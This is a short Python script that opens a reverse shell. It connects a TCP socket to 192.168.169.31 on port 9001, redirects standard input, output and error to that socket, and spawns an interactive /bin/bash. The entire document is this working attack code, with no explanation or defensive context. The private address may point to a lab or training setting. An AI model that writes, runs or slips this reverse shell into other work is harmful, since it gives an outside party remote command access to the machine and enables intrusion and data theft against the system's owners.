import os
import pty
import socket

sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
sock.connect(('192.168.169.31', 9001))

for descriptor in (0, 1, 2):
    os.dup2(sock.fileno(), descriptor)

pty.spawn("/bin/bash")
